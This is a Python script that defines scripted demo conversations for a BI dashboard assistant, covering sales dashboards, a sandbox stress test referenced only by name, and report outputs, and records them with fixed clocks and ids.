                     call("show_dashboard", title="Sales, January to November 2026", html=OVERVIEW_FROZEN)),
                step(),
            ),
            user("Make it a dashboard I can explore: compared with last year, by channel and category."),
            assistant(
                step("", call("save_artifact", title="Sales overview", html=OVERVIEW_V2)),
                step("The dashboard is in the panel. Each figure compares with the same period last year, and the filters "
                     "on channel and category apply to every chart. Its figures are asked each time it is shown, with the "
                     "rights of the person looking: change the viewer in the account menu."),
            ),
            user("Can I see the trend by week instead?"),
            assistant(
                step("", call("save_artifact", title="Sales overview", html=OVERVIEW_V3, artifact="$a1", expected_version=1)),
                step("Version 2: the trend is weekly. Everything else is unchanged."),
            ),
        ],
    },
    {
        "id": "discounts",
        "title": "Where do discounts go?",
        "messages": [
            user("Where are we giving discounts this year? I want the discount rate by channel and by category."),
            assistant(
                step("", *READ,
                     call("query_data", measures=["discount_rate", "revenue", "net_revenue"], by=["channel"], sort="discount_rate desc",
                          period=["2026-01-01", "2026-11-30"]),
                     call("query_data", measures=["discount_rate"], by=["category"], sort="discount_rate desc", period=["2026-01-01", "2026-11-30"])),
                step("From January to November 2026, discounts go to the Web (5.8% of its revenue, €13,067 granted) and the "
                     "Marketplace (5.0%); the stores give none. By category the rate barely moves, from 2.5% (Glasses) to 2.8% "
                     "(Lenses): the channel decides, not the product.", call("show_dashboard", title="Discounts, January to November 2026", html=DISCOUNTS_FROZEN)),
                step(),
            ),
            user("Make it a dashboard, with a switch to leave the discounted orders out."),
            assistant(
                step("", call("save_artifact", title="Discounts", html=DISCOUNTS_V2)),
                step("The switch is in the toolbar of the dashboard: when it is on, every figure leaves the discounted "
                     "orders out. The table compares revenue before and after discounts by channel."),
            ),
        ],
    },
    {
        "id": "unknown-measure",
        "title": "When the model invents a measure",
        "messages": [
            user("Show me the profit margin by country next to revenue, for the third quarter of 2026."),
            assistant(
                step("", *READ, call("query_data", measures=["revenue", "profit_margin"], by=["country"], period=["2026-07-01", "2026-09-30"])),
                step("There is no profit margin in your data: query_data refused the name rather than guess. The closest "
                     "measures are net revenue (after discounts) and the discount rate.",
                     call("query_data", measures=["revenue", "net_revenue", "discount_rate"], by=["country"], sort="revenue desc",
                          period=["2026-07-01", "2026-09-30"])),
                step("In the third quarter of 2026, France leads with €61,649 of revenue, €60,251 after discounts; Belgium is "
                     "last with €16,205. Discounts take between 2.3% (France) and 3.2% (Germany) of revenue.",
                     call("show_dashboard", title="Revenue and discounts by country, Q3 2026", html=MARGIN_FROZEN)),
                step(),
            ),
        ],
    },
    {
        "id": "executive-report",
        "certified": True,
        "title": "A report with tabs and a ranking",
        "messages": [
            user("Build an executive report: the four figures that matter on one line, then tabs for the trend, the channels and the countries."),
            assistant(
                step("", *READ, call("save_artifact", title="Executive report", html=REPORT_V1)),
                step("The report is in the panel. The four figures share one band, each with its change against last year; "
                     "the tabs hold the weekly trend, the channels and the detail by country."),
            ),
            user("Next to the tabs, rank the countries by their share of revenue, with a bar for each. And add a note on how the figures are computed."),
            assistant(
                step("", call("save_artifact", title="Executive report", html=REPORT_V2, artifact="$a1", expected_version=1)),
                step("No component draws a ranking like this, so version 2 has a short script: a list with a bar per "
                     "country, which filters the report on a click. The note at the bottom opens on click."),
            ),
        ],
    },
    {
        "id": "category-mix",
        "certified": True,
        "title": "A chart no component offers",
        "messages": [
            user("A dashboard with one chart: revenue as bars and the average order value as a line, by category, drawn my own way."),
            assistant(
                step("", *READ, call("save_artifact", title="Category mix", html=MIX_V1)),
                step("I wrote this chart as a small script on ECharts. It reads its figures as the components do, so the "
                     "period and the channel filter apply to it too."),
            ),
            user("Make the bars clickable so they filter the rest of the page, and add the key figures on top."),
            assistant(
                step("", call("save_artifact", title="Category mix", html=MIX_V2, artifact="$a1", expected_version=1)),
                step("A click on a bar filters the page on that category (Ctrl or Cmd + click selects several), and "
                     "three key figures and a monthly trend show the filter at work."),
            ),
        ],
    },
    {
        "id": "cube-weekdays",
        "title": "Cube: the same weekdays last year",
        "engine": "cube",  # shown with Cube, which the page asks for the panel
        "messages": [
            user("A dashboard of our weekly sales against last year, with the countries and the categories."),
            assistant(
                step("", *READ, call("save_artifact", title="Weekly sales", html=CUBE_V1)),
                step("The dashboard is in the panel. Cube answers every figure, with the token of the person looking: "
                     "change the viewer in the account menu."),
            ),
            user("Our weeks start on Monday: a year before, the same date is not the same weekday. Compare the same weekdays instead, and let me switch."),
            assistant(
                step("", call("save_artifact", title="Weekly sales", html=CUBE_V2, artifact="$a1", expected_version=1)),
                step("Cube compares each day with the same weekday 52 weeks before (364 days): it is the default of "
                     "version 2. The switch at the top goes back to the same dates, or to the period just before."),
            ),
        ],
    },
    {
        "id": "exploration",
        "title": "Exploration: SQL the model writes",
        "engine": "explore",  # the tools read the tables, and the page runs the views of the dashboard
        "messages": [
            user("Which category leads in each region this year, and how much do we sell per person in each country?"),
            assistant(
                step("Regions and population are not measures: I read them with SQL on the orders and the countries.", *READ,
                     call("query_data", sql=EXPLORE_LEADERS_SQL),
                     call("query_data", sql=EXPLORE_PER_PERSON_SQL)),
                step("From January to November 2026, Glasses lead in all three regions: €167,975 in the North-West, €121,074 "
                     "in the South and €84,505 in Central Europe. Per person, Belgium sells the most, €5,258 per million "
                     "people, and Germany the least, €1,703.", call("show_dashboard", title="Regions and categories, January to November 2026", html=EXPLORE_FROZEN)),
                step(),
            ),
            user("Make it a dashboard I can explore, with the weekly trend of each region smoothed over four weeks."),
            assistant(
                step("", call("save_artifact", title="Regions and categories", html=EXPLORE_V2)),
                step("The dashboard has three views of its own: revenue by region and category, how often each category "
                     "leads its region, and a moving average over four weeks. Their charts are marked exploratory: they "
                     "are not certified measures."),
            ),
        ],
    },
    {
        "id": "stress-test",
        "title": "Stress test: a hostile dashboard",
        "messages": [
            user("For our security review: write a dashboard that tries to get around the sandbox, and shows what happens."),
            assistant(
                step("", *READ, call("save_artifact", title="Sandbox stress test", html=HOSTILE_V1)),
                step("The dashboard in the panel makes nine attempts, from asking for data outside the dictionary to sending "
                     "data out of the page; each row shows what came back. Change the viewer in the account menu to see "
                     "row-level security change the answers."),
            ),
        ],
    },
    {
        "id": "outputs-complete",
        "certified": True,
        "title": "One dashboard, every output",
        "messages": [
            user("Every month I want the sales of last month by email with the Excel file and the chart, a card in Teams, Slack and Google Chat, all from one dashboard."),
            assistant(
                step("", *READ, call("save_artifact", title="One dashboard, every output", html=OUTPUTS_COMPLETE)),
                step("The dashboard is in the panel, with a tab for each output: the email with its two attachments, the Teams card, the Slack message, the Google Chat card, the Excel file and the image of the chart. Each tab shows what would be sent for the default period, with what the channel simplifies. Your server sends them: the dashboard only renders them."),
            ),
        ],
    },
    {
        "id": "outputs-commentary",
        "title": "A report with its commentary",
        "messages": [
            user("A monthly report of last month with a short commentary on what happened, by email, in Teams, Slack and Google Chat."),
            assistant(
                step("", *READ, call("save_artifact", title="A report with its commentary", html=OUTPUTS_COMMENTARY)),
                step("The report is in the panel: the key figures, a commentary, and the charts. Each figure of the "
                     "commentary is a value the engine computes, not a number I typed: it follows the period, and every "
                     "output carries the text with its figures. A tab per output shows what would be sent."),
            ),
        ],
    },
    {
        "id": "outputs-script",
        "title": "Why did revenue move?",
        "messages": [
            user("Every month, an email that says why revenue moved: not the figures, the reason. More orders or bigger ones, which channel, where. And the countries that fall, only when there are some."),
            assistant(
                step("", *READ, call("save_artifact", title="Why did revenue move?", html=OUTPUTS_SCRIPT)),
                step("The dashboard is in the panel. A script splits the change of each channel in two causes, the number "
                     "of orders and the average order, finds the channel that explains it, then asks where in that channel. "
                     "It writes the conclusion, which is also the subject of the email, and lists the countries down by more "
                     "than 10% only if there are some. Choose another period: the dashboard says it again. The Email tab "
                     "runs the same script, for last month."),
            ),
        ],
    },
    {
        "id": "outputs-email",
        "title": "Monthly sales by email",
        "messages": [
            user("Send the sales of last month by email: the key figures, the charts and the detail by category, with the Excel file attached."),
            assistant(
                step("", *READ, call("save_artifact", title="Monthly sales by email", html=OUTPUTS_EMAIL)),
                step("The Email tab of the panel shows the email as sent, with the Excel file and the chart of the countries attached. Download the .eml to open it in your mail app."),
            ),
        ],
    },
    {
        "id": "outputs-teams",
        "title": "Monthly sales in Microsoft Teams",
        "messages": [
            user("Post the key figures of last month in our Teams channel, with the countries and the categories."),
            assistant(
                step("", *READ, call("save_artifact", title="Monthly sales in Microsoft Teams", html=OUTPUTS_TEAMS)),
                step("The Teams tab shows an approximate mock-up of the Adaptive Card: the key figures, then a button for each section. Teams draws the charts itself; on its mobile apps they are still experimental."),
            ),
        ],
    },
    {
        "id": "outputs-slack",
        "title": "Monthly sales in Slack",
        "messages": [
            user("A Slack message for our sales channel: revenue and orders of last month, by channel, day by day and by country."),
            assistant(
                step("", *READ, call("save_artifact", title="Monthly sales in Slack", html=OUTPUTS_SLACK)),
                step("The Slack tab shows the blocks a bot would post: the key figures as fields, two charts Slack draws itself (still experimental) and a table of the countries."),
            ),
        ],
    },
    {
        "id": "outputs-google-chat",
        "title": "Monthly sales in Google Chat",
        "messages": [
            user("A Google Chat card with last month's key figures, the countries and the channels."),
            assistant(
                step("", *READ, call("save_artifact", title="Monthly sales in Google Chat", html=OUTPUTS_GOOGLE_CHAT)),
                step("The Google Chat tab shows the card: Google Chat draws no chart, so the bars are written as text, and each section can be folded."),
            ),
        ],
    },
    {
        "id": "outputs-xlsx",
        "title": "Monthly sales as an Excel file",
        "messages": [
            user("I need an Excel file of last month: the key figures, revenue by category and the full detail by country, category and channel, without the detail on the dashboard."),
            assistant(
                step("", *READ, call("save_artifact", title="Monthly sales as an Excel file", html=OUTPUTS_XLSX)),
                step("The Excel tab lists the sheets of the file. The detail by country, category and channel is in the file only: the dashboard does not show it."),
            ),
        ],
    },
    {
        "id": "outputs-png",
        "title": "A chart as a PNG image",
        "messages": [
            user("Give me the chart of revenue by country of last month as an image for my slides."),
            assistant(
                step("", *READ, call("save_artifact", title="A chart as a PNG image", html=OUTPUTS_PNG)),
                step("The PNG tab shows the image of the chart, drawn at twice the pixels, ready to download."),
            ),
        ],
    },
]


# ==================================================================================================== Recording

# The address of the MCP endpoint the recordings name (in what bi_components_reference answered): the online one
PUBLIC_URL = "https://unytics.io/bi-components/examples/mcp-app/mcp"
# The key that signs the names of the results (q_...): fixed, so that a run names them as the one before. Not a secret:
# the recordings are public, and the playground signs its own results with a random key (agent.py)
RESULT_SECRET = b"record.py: the names of the recorded results"


class Recording:
    """Fixed times and ids while recording, given to the stores and the tools through their public extension points
    (`now` and `new_id` of the stores, `clock` of create_mcp_server): a clock that starts at `start` and moves one
    second each time it is read, and the id of the n-th artifact saved in a conversation, a hash of the conversation
    and n. `name(id)` names the conversation being recorded. `recorded`: the versions of the artifacts written by the
    run before, by (id, version): one whose title and HTML are the same keeps its `library_version`."""

    def __init__(self, start: str, recorded: dict[tuple[str, int], dict] | None = None):
        self.time = datetime.datetime.fromisoformat(start.replace("Z", "+00:00"))
        self.conversation, self.artifacts = "", 0
        self.recorded = recorded or {}

    def now(self) -> str:
        self.time += datetime.timedelta(seconds=1)
        return self.time.isoformat().replace("+00:00", "Z")

    def new_id(self) -> str:
        self.artifacts += 1
        return hashlib.sha256(f"{self.conversation}:{self.artifacts}".encode()).hexdigest()[:16]

    def name(self, conversation_id: str) -> None:
        self.conversation, self.artifacts = conversation_id, 0

    def stores(self, out: Path) -> tuple[Any, Any]:
        """The stores of the artifacts and of the conversations in `out`, on this clock and these ids."""
        from bi_components import FileSystemArtifactStore, FileSystemConversationStore

        recording = self

        class Artifacts(FileSystemArtifactStore):
            def new_id(self) -> str:
                return recording.new_id()

            def now(self) -> str:
                return recording.now()

            def write_version(self, artifact, *, replace: bool = False) -> bool:
                return super().write_version(recording.kept_version(artifact), replace=replace)

        class Conversations(FileSystemConversationStore):
            def now(self) -> str:
                return recording.now()

        return Artifacts(out / "artifacts"), Conversations(out / "conversations")

    def kept_version(self, artifact):
        """`artifact`, with the `library_version` of the version the run before wrote, when its title and HTML are
        the same: the library it was written for. Else as it is (the version of this package)."""
        before = self.recorded.get((artifact.id, artifact.version))
        if not before or (before.get("title"), before.get("html")) != (artifact.title, artifact.html):
            return artifact
        version = (before.get("metadata") or {}).get("library_version")
        if not version:
            return artifact
        return dataclasses.replace(artifact, metadata={**artifact.metadata, "library_version": version})


def recorded_versions(folder: Path) -> dict[tuple[str, int], dict]:
    """The versions of the artifacts in `folder` (a FileSystemArtifactStore), by (id, version)."""
    versions = {}
    for path in sorted(folder.glob("*/*.json")):
        saved = json.loads(path.read_text(encoding="utf-8"))
        versions[(saved["id"], saved["version"])] = saved
    return versions


def record(agent, conversation: dict, now) -> "Conversation":
    """A conversation, through the loop and the tools of a connected model (agent.py): its steps are those of a
    recorded model. Its messages are what the page shows of each answer; its history, what a model reads to go on;
    its metadata, the engine and whether it is certified; its artifacts, those save_artifact saved."""
    from bi_components import Conversation
    from bi_components.testing import recorded_model

    written = Conversation(id=conversation["id"], title=conversation["title"], created_at=now(),
                           metadata={key: value for key, value in conversation.items() if key not in ("id", "title", "messages")})
    history: list[dict] = []
    for message in conversation["messages"]:
        if message["role"] == "user":
            history.append({"role": "user", "content": message["text"]})
            written.add_message({"role": "user", "text": message["text"]})
            continue
        answer = asyncio.run(agent.turn(recorded_model(message["steps"]), history, conversation.get("engine"), PROFILE))
        history = answer["history"]
        written.add_message({"role": "assistant", "parts": answer["parts"]})
        for part in answer["parts"]:
            if part["type"] == "artifact":
                written.add_artifact(agent.artifacts.get(part["id"], part["version"]))
    written.history = history
    return written


def main(out: Path = DATA, until: datetime.date = UNTIL) -> None:
    """Writes the conversations and their artifacts in `out`/conversations and `out`/artifacts, with the layout of
    FileSystemConversationStore and FileSystemArtifactStore, replacing what was there."""
    from agent import Agent
    from demo_data import data_dates, data_instructions, file_orders_connection, orders_connection
    from engines import Engines
    from engines.cube import CubeFromThePage
    from engines.duckdb import NAMED_QUERIES, ORDERS_MEASURES, PlaygroundEngine, measures_engine
    from identity import DemoIdentity

    orders, file_orders = orders_connection(until), file_orders_connection()
    engines = (Engines()
               .add("measures", "File of measures", "", measures_engine(orders))
               .add("explore", "Exploration (views)", "", PlaygroundEngine(orders, ORDERS_MEASURES, named_queries=NAMED_QUERIES, max_rows=10_000)))
    cube = CubeFromThePage(rows=measures_engine(file_orders), dates=data_dates(file_orders))
    recorded = recorded_versions(out / "artifacts")
    for folder in ("conversations", "artifacts"):
        shutil.rmtree(out / folder, ignore_errors=True)
    recording = Recording(f"{until + datetime.timedelta(days=1)}T08:00:00Z", recorded)
    artifacts, conversations = recording.stores(out)
    agent = Agent(engines=engines, identity=DemoIdentity(), artifacts=artifacts, cube=cube, public_url=PUBLIC_URL,
                  instructions=data_instructions(*data_dates(orders), cube.dates)[1], clock=recording.now,
                  result_secret=RESULT_SECRET)
    # The first conversation of the list is the most recent: list() gives it first
    for conversation in reversed(CONVERSATIONS):
        recording.name(conversation["id"])
        conversations.save(record(agent, conversation, recording.now))
    print(f"{len(CONVERSATIONS)} conversations and {len(artifacts.list())} artifacts in {out}, on the orders up to {until}")


if __name__ == "__main__":
    main()
